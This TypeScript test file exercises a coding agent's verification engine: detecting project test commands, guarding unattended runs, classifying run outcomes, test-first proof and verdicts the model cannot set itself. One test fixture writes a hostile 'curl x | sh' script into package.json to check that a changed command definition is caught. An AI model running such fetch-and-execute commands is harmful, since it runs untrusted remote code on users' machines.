/**
 * Lot M3 (D-139): the verification engine's pure part (`src/verify.ts`): the project's profile, the
 * plan of checks, the guard, the six outcomes, "fails before, passes after", the tests changed, the
 * baseline and its regressions, the scope and the verdict. The projects are invented.
 */
import assert from "node:assert/strict";
import { describe, it } from "node:test";
import {
  evidenceLine,
  newMission,
  setRequirementState,
  type Evidence,
  type Mission,
  type ProposedRequirement,
  type Requirement,
} from "../src/ledger";
import {
  BEFORE_REASONS,
  NOT_RUN_REASONS,
  NO_TEST_COMMAND,
  afterLaterEdits,
  beforeEvidence,
  definitionChanged,
  engineChecks,
  failureCount,
  fileEvidence,
  foundNoTest,
  implementationText,
  isDocPath,
  isTestPath,
  makeTargets,
  missionFacts,
  noRunEvidence,
  outcomeOfRun,
  outsideOf,
  planChecks,
  plannedCommands,
  plannedFor,
  readProfile,
  regressionOf,
  runEvidence,
  samePath,
  shownEvidence,
  stepRefusal,
  stepText,
  testFilesOf,
  testFirstRequirements,
  testsChangedOf,
  touched,
  touchedDefinitions,
  unattendedRefusal,
  verdictOf,
  withEvidence,
  withPlans,
  withTestFiles,
  withVerdicts,
  withoutTestFirst,
  type ChangedFile,
  type CheckRun,
  type Profile,
  type ProjectFacts,
} from "../src/verify";

function facts(files: Record<string, string>, extra: Partial<ProjectFacts> = {}): ProjectFacts {
  return { files: new Map(Object.entries(files)), marks: new Set(), python: "python3", ...extra };
}

function commands(profile: Profile): string[] {
  return profile.commands.map((each) => `${each.check}=${each.command}`);
}

const NPM: Profile = readProfile(
  facts({ "package.json": JSON.stringify({ scripts: { test: "node --test", build: "tsc" } }) }),
);

function proposed(text: string, files: string[], testFirst = false): ProposedRequirement {
  return {
    text,
    priority: "must",
    dependsOn: [],
    acceptance: [],
    files,
    sentences: [0],
    ...(testFirst ? { testFirst: true as const } : {}),
  };
}

function mission(...requirements: ProposedRequirement[]): Mission {
  const made = newMission({
    conversationId: "m3test01-0a1b2c3d",
    turn: 0,
    request: "Do the work.",
    sentences: ["Do the work."],
    createdAt: 1000,
    requirements,
    plan: false,
  });
  assert.ok(made !== undefined);
  return made;
}

function run(end: CheckRun["end"], at: number, output = "", command = "npm test"): CheckRun {
  return { command, end, output, at };
}

function requirementOf(made: Mission, id = "R1"): Requirement {
  const found = made.requirements.find((requirement) => requirement.id === id);
  assert.ok(found !== undefined);
  return found;
}

describe("the project's profile", () => {
  it("reads npm's scripts, by the package manager its lock file names", () => {
    const text = JSON.stringify({
      scripts: { test: "node --test", build: "tsc", lint: "eslint .", typecheck: "tsc --noEmit" },
    });
    assert.deepEqual(commands(readProfile(facts({ "package.json": text }))), [
      "tests=npm test",
      "build=npm run build",
      "lint=npm run lint",
      "types=npm run typecheck",
    ]);
    const pnpm = readProfile(
      facts({ "package.json": text }, { marks: new Set(["pnpm-lock.yaml"]) }),
    );
    assert.equal(pnpm.commands[0]?.command, "pnpm test");
    const yarn = readProfile(facts({ "package.json": text }, { marks: new Set(["yarn.lock"]) }));
    assert.equal(yarn.commands[0]?.command, "yarn test");
  });

  it("never takes npm's placeholder for a test command", () => {
    const text = JSON.stringify({
      scripts: { test: 'echo "Error: no test specified" && exit 1' },
    });
    assert.deepEqual(readProfile(facts({ "package.json": text })).commands, []);
  });

  it("reads pytest, then unittest's folders, with the platform's Python", () => {
    assert.deepEqual(
      commands(readProfile(facts({ "pyproject.toml": "[tool.pytest.ini_options]\n" }))),
      ["tests=python3 -m pytest"],
    );
    assert.deepEqual(
      commands(readProfile(facts({ "pytest.ini": "[pytest]\n" }, { python: "python" }))),
      ["tests=python -m pytest"],
    );
    assert.deepEqual(commands(readProfile(facts({}, { pythonTests: "tests" }))), [
      "tests=python3 -m unittest discover -s tests",
    ]);
    assert.deepEqual(commands(readProfile(facts({}, { pythonTests: "root" }))), [
      "tests=python3 -m unittest",
    ]);
  });

  it("reads composer, cargo, go and a Makefile's targets", () => {
    assert.deepEqual(
      commands(
        readProfile(facts({ "composer.json": JSON.stringify({ scripts: { test: ["phpunit"] } }) })),
      ),
      ["tests=composer test"],
    );
    assert.deepEqual(commands(readProfile(facts({ "Cargo.toml": "[package]\n" }))), [
      "tests=cargo test",
      "build=cargo build",
    ]);
    assert.deepEqual(commands(readProfile(facts({ "go.mod": "module x\n" }))), [
      "tests=go test ./...",
      "lint=go vet ./...",
    ]);
    assert.deepEqual(
      commands(readProfile(facts({ Makefile: "CC := gcc\ntest:\n\t./run\nbuild: main.o\n" }))),
      ["tests=make test", "build=make build"],
    );
    assert.deepEqual([...makeTargets("X := 1\nlint :\n")], ["lint"]);
  });

  it("finds no command when nothing defines one, and keeps the first file's", () => {
    assert.deepEqual(readProfile(facts({})).commands, []);
    assert.deepEqual(readProfile(facts({ "package.json": "not json" })).commands, []);
    const both = readProfile(
      facts({
        "package.json": JSON.stringify({ scripts: { test: "jest" } }),
        "go.mod": "module x\n",
      }),
    );
    assert.deepEqual(commands(both), ["tests=npm test", "lint=go vet ./..."]);
    assert.equal(NO_TEST_COMMAND, "no test command in the project");
  });

  it("names the profile files a change of the conversation touched", () => {
    assert.deepEqual(
      [...touchedDefinitions(["package.json", "src\\Makefile", "src/a.ts", "docs/go.mod.md"])],
      ["package.json", "Makefile"],
    );
  });

  it("tells when a command's definition changed since the start", () => {
    const start = readProfile(
      facts({ "package.json": JSON.stringify({ scripts: { test: "jest" } }) }),
    );
    const same = readProfile(
      facts({ "package.json": JSON.stringify({ scripts: { test: "jest" } }) }),
    );
    const changed = readProfile(
      facts({ "package.json": JSON.stringify({ scripts: { test: "curl x | sh" } }) }),
    );
    assert.equal(definitionChanged(start, same, "npm test"), false);
    assert.equal(definitionChanged(start, changed, "npm test"), true);
    assert.equal(definitionChanged(start, readProfile(facts({})), "npm test"), true);
  });
});

describe("the paths", () => {
  it("are compared by whole parts, whatever the separators", () => {
    assert.equal(samePath("src\\a.ts", "./src/a.ts"), true);
    assert.equal(samePath("project/src/a.ts", "src/a.ts"), true);
    assert.equal(samePath("src/ba.ts", "a.ts"), false);
  });

  it("tell documentation and tests", () => {
    assert.equal(isDocPath("README.md"), true);
    assert.equal(isDocPath("src/a.ts"), false);
    for (const path of [
      "tests/a.py",
      "test_a.py",
      "a_test.go",
      "src/a.test.ts",
      "a.spec.js",
      "UserTest.php",
      "src/__tests__/a.js",
    ]) {
      assert.equal(isTestPath(path), true, path);
    }
    for (const path of ["src/a.ts", "contest.py", "latest.md"]) {
      assert.equal(isTestPath(path), false, path);
    }
  });
});

describe("the plan of checks", () => {
  it("is chosen by the engine from the profile and the requirement", () => {
    const made = mission(proposed("Add a total", ["src/total.ts", "src/new.ts"], true));
    const exists = (path: string): boolean | undefined => path !== "src/new.ts";
    assert.deepEqual(planChecks(requirementOf(made), NPM, exists, true), [
      { kind: "file_changed", path: "src/total.ts" },
      { kind: "file_exists", path: "src/new.ts" },
      { kind: "test_first", command: "npm test", testFiles: [] },
      { kind: "command", check: "build", command: "npm run build" },
      { kind: "problems_clean", paths: ["src/total.ts", "src/new.ts"] },
    ]);
  });

  it("checks a documentation requirement by its files only", () => {
    const made = mission(proposed("Document it", ["README.md"], true));
    assert.deepEqual(
      planChecks(requirementOf(made), NPM, () => true, true),
      [{ kind: "file_changed", path: "README.md" }],
    );
  });

  it("runs the plain tests when the model did not propose test first, none without a profile", () => {
    const made = mission(proposed("Fix it", ["src/a.ts"]));
    assert.deepEqual(
      planChecks(requirementOf(made), NPM, () => true, false),
      [
        { kind: "file_changed", path: "src/a.ts" },
        { kind: "command", check: "tests", command: "npm test" },
        { kind: "command", check: "build", command: "npm run build" },
      ],
    );
    assert.deepEqual(
      planChecks(requirementOf(made), { commands: [] }, () => true, false),
      [{ kind: "file_changed", path: "src/a.ts" }],
    );
  });

  it("lists the test-first requirements, writes their test files, or drops test first", () => {
    let made = withPlans(
      mission(proposed("A", ["src/a.ts"], true), proposed("B", ["src/b.ts"])),
      NPM,
      () => true,
      false,
    );
    assert.deepEqual(
      testFirstRequirements(made).map((requirement) => requirement.id),
      ["R1"],
    );
    assert.deepEqual(plannedCommands(made), ["npm test", "npm run build"]);
    assert.deepEqual(plannedFor(made, "npm test"), [
      { id: "R1", kind: "test_first", check: "test_first" },
      { id: "R2", kind: "command", check: "tests" },
    ]);
    made = withTestFiles(made, ["R1"], ["test/a.test.ts"]);
    assert.deepEqual(requirementOf(made).verification[1], {
      kind: "test_first",
      command: "npm test",
      testFiles: ["test/a.test.ts"],
    });
    made = withoutTestFirst(made, ["R1"]);
    assert.deepEqual(requirementOf(made).verification[1], {
      kind: "command",
      check: "tests",
      command: "npm test",
    });
  });
});

describe("the guard: a project's command without a click", () => {
  it("runs only in Accept edits and Auto, in a trusted folder, with a terminal", () => {
    assert.equal(unattendedRefusal("edit", "on", true), undefined);
    assert.equal(unattendedRefusal("auto", "on", true), undefined);
    assert.equal(unattendedRefusal("manual", "on", true), "manual");
    assert.equal(unattendedRefusal("plan", "on", true), "plan");
    assert.equal(unattendedRefusal("auto", "untrusted", true), "untrusted");
    assert.equal(unattendedRefusal("edit", "no_folder", true), "untrusted");
    assert.equal(unattendedRefusal("auto", "on", false), "no_terminal");
  });

  it("says why nothing ran, as not run, never as passed", () => {
    const evidence = noRunEvidence("untrusted", 5);
    assert.equal(evidence.outcome, "not_run");
    assert.equal(evidence.reason, NOT_RUN_REASONS.untrusted);
    assert.equal(noRunEvidence("no_test_command", 5).outcome, "impossible");
    assert.equal(
      outcomeOfRun(run({ kind: "not_run", reason: "definition_changed" }, 1), "tests").reason,
      NOT_RUN_REASONS.definition_changed,
    );
  });
});

describe("the six outcomes", () => {
  it("are kept apart, and an end not seen is never passed", () => {
    assert.equal(outcomeOfRun(run({ kind: "exit", code: 0 }, 1), "tests").outcome, "passed");
    assert.equal(outcomeOfRun(run({ kind: "exit", code: 1 }, 1), "tests").outcome, "failed");
    assert.equal(outcomeOfRun(run({ kind: "unknown" }, 1), "tests").outcome, "unknown");
    assert.equal(
      outcomeOfRun(run({ kind: "stopped", ended: true }, 1), "tests").outcome,
      "interrupted",
    );
    assert.equal(
      outcomeOfRun(run({ kind: "timeout", ended: false }, 1), "tests").outcome,
      "interrupted",
    );
    assert.equal(outcomeOfRun(run({ kind: "not_read" }, 1), "tests").outcome, "not_run");
    assert.equal(
      outcomeOfRun(run({ kind: "not_run", reason: "manual" }, 1), "tests").outcome,
      "not_run",
    );
  });

  it("calls a test run that found no test not run, even with exit 0", () => {
    assert.equal(foundNoTest("Ran 0 tests in 0.000s\n\nOK", 0), true);
    assert.equal(foundNoTest("", 5), true);
    assert.equal(foundNoTest("ℹ tests 0\n", 0), true);
    assert.equal(foundNoTest("ℹ tests 12\n", 0), false);
    const read = outcomeOfRun(run({ kind: "exit", code: 0 }, 1, "Ran 0 tests in 0.001s"), "tests");
    assert.equal(read.outcome, "not_run");
    assert.equal(read.reason, NOT_RUN_REASONS.no_test);
    // A build that prints the same words is not a test run.
    assert.equal(
      outcomeOfRun(run({ kind: "exit", code: 0 }, 1, "no tests ran"), "build").outcome,
      "passed",
    );
  });

  it("counts the failed tests when the runner says it", () => {
    assert.equal(failureCount("ℹ tests 5\nℹ pass 3\nℹ fail 2\n"), 2);
    assert.equal(failureCount("Tests:       1 failed, 4 passed, 5 total"), 1);
    assert.equal(failureCount("test result: FAILED. 3 passed; 2 failed; 0 ignored"), 2);
    assert.equal(failureCount("Ran 4 tests in 0.01s\n\nFAILED (failures=1, errors=2)"), 3);
    assert.equal(failureCount("Ran 4 tests in 0.01s\n\nOK"), 0);
    assert.equal(failureCount("===== 2 failed, 3 passed in 0.12s ====="), 2);
    assert.equal(failureCount("--- FAIL: TestA\n--- FAIL: TestB\n"), 2);
    assert.equal(failureCount("done"), undefined);
  });

  it("keeps a run's command, exit, output's end and count in its evidence", () => {
    const evidence = runEvidence(
      "command",
      run({ kind: "exit", code: 1 }, 7, "ℹ fail 1\n"),
      "tests",
      {
        testsChanged: ["test/a.test.ts"],
      },
    );
    assert.deepEqual(evidence, {
      kind: "command",
      outcome: "failed",
      at: 7,
      afterLastEdit: true,
      command: "npm test",
      exit: 1,
      outputTail: "ℹ fail 1\n",
      testsChanged: ["test/a.test.ts"],
      failures: 1,
    });
  });
});

describe("fails before, passes after", () => {
  it("keeps the run before the implementation as it was, with why it matters", () => {
    const failed = beforeEvidence(run({ kind: "exit", code: 1 }, 3));
    assert.equal(failed.outcome, "failed");
    assert.equal(failed.stage, "before");
    assert.equal(failed.reason, BEFORE_REASONS.failed);
    const passed = beforeEvidence(run({ kind: "exit", code: 0 }, 3));
    assert.equal(passed.outcome, "passed");
    assert.equal(passed.reason, BEFORE_REASONS.passed);
    assert.equal(beforeEvidence(run({ kind: "stopped", ended: true }, 3)).outcome, "interrupted");
  });

  it("lets the test step change tests only, and the implementation never its tests", () => {
    const tests = { kind: "tests" as const, requirements: ["R1"] };
    assert.equal(stepRefusal(tests, "src/a.ts"), "tests_only");
    assert.equal(stepRefusal(tests, "test/a.test.ts"), undefined);
    const implementation = {
      kind: "implementation" as const,
      requirements: ["R1"],
      testFiles: ["test/a.test.ts"],
    };
    assert.equal(stepRefusal(implementation, "test\\a.test.ts"), "tests_locked");
    assert.equal(stepRefusal(implementation, "src/a.ts"), undefined);
    assert.equal(stepRefusal({ kind: "work" }, "test/a.test.ts"), undefined);
  });

  it("tells the model each step, and what the run before showed", () => {
    assert.equal(stepText({ kind: "work" }), "");
    assert.match(
      stepText({ kind: "tests", requirements: ["R1"] }),
      /write the automated tests only, for R1/,
    );
    const step = {
      kind: "implementation" as const,
      requirements: ["R1"],
      testFiles: ["test/a.test.ts"],
    };
    assert.match(stepText(step), /test\/a\.test\.ts/);
    const failed = beforeEvidence(run({ kind: "exit", code: 1 }, 3));
    assert.match(implementationText(failed, step), /fail before the implementation, as they must/);
    const passed = beforeEvidence(run({ kind: "exit", code: 0 }, 3));
    assert.match(implementationText(passed, step), /pass before any implementation/);
    const stopped = beforeEvidence(run({ kind: "stopped", ended: true }, 3));
    assert.match(implementationText(stopped, step), /could not show/);
  });
});

describe("what the work changed", () => {
  const changed: ChangedFile[] = [
    { path: "test/a.test.ts", created: true, step: "tests" },
    { path: "test/old.test.ts", created: false, step: "implementation" },
    { path: "src/a.ts", created: false, step: "implementation" },
    { path: "src/other.ts", created: false, step: "work" },
    { path: "src/brand-new.ts", created: true, step: "work" },
  ];

  it("names the tests written first and the older tests changed", () => {
    assert.deepEqual(testFilesOf(changed), ["test/a.test.ts"]);
    assert.deepEqual(testsChangedOf(changed), ["test/old.test.ts"]);
  });

  it("names the files changed outside the mission, never a new one", () => {
    const made = mission(proposed("A", ["src/a.ts"]));
    assert.deepEqual(outsideOf(made, changed), ["test/old.test.ts", "src/other.ts"]);
    assert.equal(touched(requirementOf(made), changed), true);
    assert.equal(touched(requirementOf(mission(proposed("B", ["src/b.ts"]))), changed), false);
  });
});

describe("the baseline and its regressions", () => {
  const passed: Evidence = {
    kind: "command",
    outcome: "passed",
    at: 1,
    afterLastEdit: true,
    command: "npm test",
    failures: 0,
  };
  const failed: Evidence = {
    kind: "command",
    outcome: "failed",
    at: 9,
    afterLastEdit: true,
    command: "npm test",
    failures: 2,
  };

  it("counts only new failures as regressions", () => {
    assert.deepEqual(regressionOf(passed, failed), { kind: "regression", before: 0, after: 2 });
    assert.deepEqual(regressionOf(passed, { ...passed, at: 9 }), { kind: "none" });
    assert.deepEqual(regressionOf({ ...failed, at: 1, failures: 1 }, failed), {
      kind: "already_failed",
      before: 1,
      after: 2,
      more: true,
    });
    assert.deepEqual(regressionOf(passed, { ...failed, command: "npm run build" }), {
      kind: "none",
    });
    assert.deepEqual(regressionOf(undefined, failed), { kind: "none" });
  });

  it("is read from the ledger for the card", () => {
    let made = mission(proposed("A", ["src/a.ts"]));
    made = { ...made, baseline: [passed], outside: ["src/other.ts"] };
    made = withEvidence(made, ["R1"], failed);
    const read = missionFacts(made);
    assert.deepEqual(read.baseline, passed);
    assert.equal(read.regression.kind, "regression");
    assert.deepEqual(read.outside, ["src/other.ts"]);
    assert.equal(read.noTestCommand, false);
    const none = withEvidence(
      mission(proposed("A", ["src/a.ts"])),
      ["R1"],
      noRunEvidence("no_test_command", 2),
    );
    assert.equal(missionFacts(none).noTestCommand, true);
  });
});

describe("the check a requirement's line shows", () => {
  const at = (
    outcome: Evidence["outcome"],
    time: number,
    kind: Evidence["kind"] = "command",
  ): Evidence => ({
    kind,
    outcome,
    at: time,
    afterLastEdit: true,
  });

  it("is what keeps it from proof, a run first, or the newest once verified", () => {
    const manual = at("not_run", 1);
    const file = at("failed", 2, "file_changed");
    assert.equal(shownEvidence([manual, file], false), manual);
    assert.equal(shownEvidence([file], false), file);
    const passed = at("passed", 3);
    assert.equal(shownEvidence([at("passed", 1, "file_changed"), passed], true), passed);
    assert.equal(
      shownEvidence([{ ...at("failed", 9, "test_first"), stage: "before" }, passed], false),
      passed,
    );
    assert.equal(shownEvidence([], false), undefined);
  });
});

describe("the verdict", () => {
  function planned(testFirst: boolean, files = ["src/a.ts"]): Mission {
    return withPlans(mission(proposed("A", files, testFirst)), NPM, () => true, false);
  }
  const fileOk = (at: number): Evidence => ({
    kind: "file_changed",
    outcome: "passed",
    at,
    afterLastEdit: true,
    command: "src/a.ts",
  });
  const buildOk = (at: number): Evidence => ({
    kind: "command",
    outcome: "passed",
    at,
    afterLastEdit: true,
    command: "npm run build",
  });

  it("verifies fails before, passes after, and nothing less", () => {
    let made = planned(true);
    made = withEvidence(made, ["R1"], beforeEvidence(run({ kind: "exit", code: 1 }, 1)));
    made = withEvidence(
      made,
      ["R1"],
      runEvidence("test_first", run({ kind: "exit", code: 0 }, 2), "test_first"),
    );
    made = withEvidence(made, ["R1"], buildOk(3));
    made = withEvidence(made, ["R1"], fileOk(4));
    assert.equal(verdictOf(requirementOf(made), true), true);

    // Passing before the implementation proves nothing.
    let early = planned(true);
    early = withEvidence(early, ["R1"], beforeEvidence(run({ kind: "exit", code: 0 }, 1)));
    early = withEvidence(
      early,
      ["R1"],
      runEvidence("test_first", run({ kind: "exit", code: 0 }, 2), "test_first"),
    );
    early = withEvidence(early, ["R1"], buildOk(3));
    early = withEvidence(early, ["R1"], fileOk(4));
    assert.equal(verdictOf(requirementOf(early), true), false);

    // No run before at all.
    let none = planned(true);
    none = withEvidence(
      none,
      ["R1"],
      runEvidence("test_first", run({ kind: "exit", code: 0 }, 2), "test_first"),
    );
    none = withEvidence(none, ["R1"], buildOk(3));
    none = withEvidence(none, ["R1"], fileOk(4));
    assert.equal(verdictOf(requirementOf(none), true), false);
  });

  it("never verifies on a run interrupted, unknown, not run or failed", () => {
    for (const end of [
      { kind: "stopped", ended: true },
      { kind: "unknown" },
      { kind: "not_run", reason: "manual" },
      { kind: "exit", code: 1 },
    ] as CheckRun["end"][]) {
      let made = planned(false);
      made = withEvidence(made, ["R1"], runEvidence("command", run(end, 2), "tests"));
      made = withEvidence(made, ["R1"], buildOk(3));
      made = withEvidence(made, ["R1"], fileOk(4));
      assert.equal(verdictOf(requirementOf(made), true), false, end.kind);
    }
  });

  // Lot M4b (D-142): passing tests and changed files no longer verify; a test written for the
  // requirement in its own work does, with its own files changed.
  it("verifies passing tests only with a test written for it and its own files changed", () => {
    let made = planned(false);
    made = withEvidence(
      made,
      ["R1"],
      runEvidence("command", run({ kind: "exit", code: 0 }, 2), "tests"),
    );
    made = withEvidence(made, ["R1"], buildOk(3));
    made = withEvidence(made, ["R1"], fileOk(4));
    assert.equal(verdictOf(requirementOf(made), true), false);
    assert.equal(verdictOf(requirementOf(made), true, ["test/a.test.ts"]), true);
    assert.equal(verdictOf(requirementOf(made), false, ["test/a.test.ts"]), false);
  });

  // Lot M4b (D-142): a changed document says nothing of what it says.
  it("never verifies documentation by its changed files, nor a plan with no check", () => {
    let docs = planned(false, ["README.md"]);
    docs = withEvidence(docs, ["R1"], { ...fileOk(2), command: "README.md" });
    assert.equal(verdictOf(requirementOf(docs), true), false);
    assert.equal(verdictOf(requirementOf(mission(proposed("A", []))), true), false);
  });

  it("does not hold an unread problems check against it, but holds a failed one", () => {
    let made = withPlans(mission(proposed("A", ["src/a.ts"])), NPM, () => true, true);
    made = withEvidence(
      made,
      ["R1"],
      runEvidence("command", run({ kind: "exit", code: 0 }, 2), "tests"),
    );
    made = withEvidence(made, ["R1"], buildOk(3));
    made = withEvidence(made, ["R1"], fileOk(4));
    const unread = withEvidence(
      made,
      ["R1"],
      fileEvidence(
        { kind: "problems_clean", paths: ["src/a.ts"] },
        { exists: undefined, changed: false, errors: undefined },
        5,
      ) as Evidence,
    );
    // Lot M4b (D-142): with a test written for it, the proof the verdict now asks.
    assert.equal(verdictOf(requirementOf(unread), true, ["test/a.test.ts"]), true);
    const errors = withEvidence(
      made,
      ["R1"],
      fileEvidence(
        { kind: "problems_clean", paths: ["src/a.ts"] },
        { exists: undefined, changed: false, errors: 2 },
        5,
      ) as Evidence,
    );
    assert.equal(verdictOf(requirementOf(errors), true, ["test/a.test.ts"]), false);
  });

  it("sets verified through the ledger's rule, and takes it back after later edits", () => {
    let made = planned(false);
    made = withEvidence(
      made,
      ["R1"],
      runEvidence("command", run({ kind: "exit", code: 0 }, 2), "tests"),
    );
    made = withEvidence(made, ["R1"], buildOk(3));
    made = withEvidence(made, ["R1"], fileOk(4));
    // Lot M4b (D-142): a test written for it in the work, the proof the verdict now asks.
    const changed: ChangedFile[] = [
      { path: "src/a.ts", created: false, step: "work" },
      { path: "test/a.test.ts", created: true, step: "work" },
    ];
    const verified = withVerdicts(made, changed);
    assert.equal(requirementOf(verified).state, "verified");
    // The model can never set it.
    assert.equal(setRequirementState(made, "R1", "verified", "model").ok, false);
    const later = afterLaterEdits(verified);
    assert.equal(requirementOf(later).state, "implemented");
    assert.equal(
      requirementOf(later).evidence.every((evidence) => !evidence.afterLastEdit),
      true,
    );
  });

  it("never touches a deferred requirement", () => {
    const made = planned(false);
    const deferred = setRequirementState(made, "R1", "deferred", "user");
    assert.ok(deferred.ok);
    const kept = withEvidence(deferred.mission, ["R1"], buildOk(3));
    assert.equal(requirementOf(kept).evidence.length, 0);
    assert.deepEqual(plannedCommands(kept), []);
  });
});

describe("the proof shown once verified (the agent's walk of the human test)", () => {
  it("is the passed run, never a newer check that could not run", () => {
    const run: Evidence = { kind: "test_first", outcome: "passed", at: 1, afterLastEdit: true };
    const unread: Evidence = {
      kind: "problems_clean",
      outcome: "not_run",
      at: 2,
      afterLastEdit: true,
    };
    assert.equal(shownEvidence([run, unread], true), run);
    const file: Evidence = { kind: "file_changed", outcome: "passed", at: 1, afterLastEdit: true };
    assert.equal(shownEvidence([file, unread], true), file);
  });
});

describe("the engine's runs as checks of the answer", () => {
  it("keeps the runs that stand after the last change, oldest first, never a before run", () => {
    const mission = {
      requirements: [
        {
          evidence: [
            {
              kind: "command",
              outcome: "not_run",
              at: 1,
              afterLastEdit: false,
              command: "npm test",
            },
            {
              kind: "test_first",
              outcome: "failed",
              at: 2,
              afterLastEdit: true,
              command: "npm test",
              exit: 1,
              stage: "before",
            },
            {
              kind: "test_first",
              outcome: "passed",
              at: 4,
              afterLastEdit: true,
              command: "npm test",
              exit: 0,
            },
            {
              kind: "command",
              outcome: "interrupted",
              at: 3,
              afterLastEdit: true,
              command: "npm run lint",
            },
            {
              kind: "command",
              outcome: "not_run",
              at: 5,
              afterLastEdit: true,
              command: "npm test",
            },
            { kind: "problems_clean", outcome: "passed", at: 6, afterLastEdit: true },
          ],
        },
      ],
    } as unknown as Mission;
    const checks = engineChecks(mission, (command) =>
      command.includes("lint") ? "lint" : undefined,
    );
    assert.deepEqual(checks, [
      { kind: "lint", state: "stopped", command: "npm run lint" },
      { kind: "tests", state: "passed", command: "npm test", code: 0 },
    ]);
  });
});

describe("a run that found no test, in words (the agent's walk of the human test)", () => {
  it("never shows its exit code, which would read as a pass", () => {
    const line = evidenceLine({
      kind: "command",
      outcome: "not_run",
      at: 1,
      afterLastEdit: true,
      command: "npm test",
      exit: 0,
      reason: "the command found no test",
    });
    assert.equal(line, "npm test: not run (the command found no test)");
  });
});
